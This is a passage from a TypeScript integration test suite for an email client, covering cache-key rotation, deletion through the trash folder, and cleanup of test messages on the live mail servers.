    assert(statsBefore.files > 0 && statsBefore.messages > 0, 'the cache is not empty');
    const store = path.join(engine.dir, 'store');
    const sample = (await filesBelow(store)).slice(0, 8);
    const old = await Promise.all(sample.map((f) => fs.readFile(f)));
    const learnedBefore = await engine.rpc('filters.learningStats');
    await engine.rpc('storage.rotateCacheKey');
    assert((await filesBelow(store)).length > 0, 'the store is still there');
    for (const [i, file] of sample.entries()) {
      const now = await fs.readFile(file).catch(() => null);
      assert(!now || !now.equals(old[i]), 'the files were written anew with the new key');
    }
    // Cached mail is thrown away with the old key and fetched again; everything else is kept.
    const suggestions = await engine.rpc('contacts.suggest', accounts[1].email.slice(0, 4), 10);
    assert(suggestions.some((s) => s.address.toLowerCase() === accounts[1].email.toLowerCase()), 'collected addresses survive the new key');
    const learnedAfter = await engine.rpc('filters.learningStats');
    assert(learnedBefore.tokens > 0 && learnedAfter.tokens === learnedBefore.tokens && learnedAfter.hamMessages === learnedBefore.hamMessages && learnedAfter.spamMessages === learnedBefore.spamMessages, 'so does what the learning filter knows');
    equal((await engine.rpc('vault.data')).accounts.length, 2, 'and the accounts');
    const row = await findMessage(1, 'INBOX', `${PREFIX} hello`);
    const view = await engine.rpc('mail.open', row.ref, OPEN);
    includes((await viewDocument(engine, view.url)).body, 'zanzibar', 'the mail is fetched again and readable');
    await engine.rpc('mail.closeView', view.token);
    await waitFor(async () => (await folders(0)).some((f) => f.role === 'trash') && (await folders(1)).some((f) => f.role === 'trash'), 'the folders of both mailboxes to be listed again', 60000, 200);
  });

  test('deleting goes to the trash first and is final from there', async () => {
    const subject = `${PREFIX} junk-me`;
    const trash = await roleFolder(1, 'trash');
    const row = (await rowsOf(1, 'INBOX')).find((r) => r.subject === subject)!;
    await engine.rpc('mail.delete', [row.ref], false);
    const inTrash = await findMessage(1, trash, subject);
    assert(!(await rowsOf(1, 'INBOX')).some((r) => r.subject === subject), 'gone from the inbox');
    await engine.rpc('mail.delete', [inTrash.ref], false);
    await waitFor(async () => !(await serverMessage(1, trash, subject)), 'the message to be removed from the server', 30000, 500);
    assert(!(await serverMessage(1, 'INBOX', subject)), 'and it is nowhere else');
  });
}

/** Removes what the tests left in the two mailboxes – straight on the server, whatever state the tests ended in. */
export async function cleanupLive(): Promise<void> {
  if (!config) return;
  if (engine) await engine.close().catch(() => undefined);
  for (const index of [0, 1]) {
    await onServer(index, async (client) => {
      const list = await client.list();
      for (const folder of list) {
        if (folder.flags?.has('\\Noselect')) continue;
        const lock = await client.getMailboxLock(folder.path);
        try {
          const found = await client.search({ header: { subject: '[mailfish-test ' } }, { uid: true });
          if (found && found.length) await client.messageDelete(found, { uid: true });
        } finally {
          lock.release();
        }
      }
      for (const folder of list) if (folder.path.startsWith('mailfish-test-')) await client.mailboxDelete(folder.path).catch(() => undefined);
    }).catch((err) => console.log(`  (cleanup of mailbox ${index + 1} failed: ${(err as Error).message})`));
  }
}
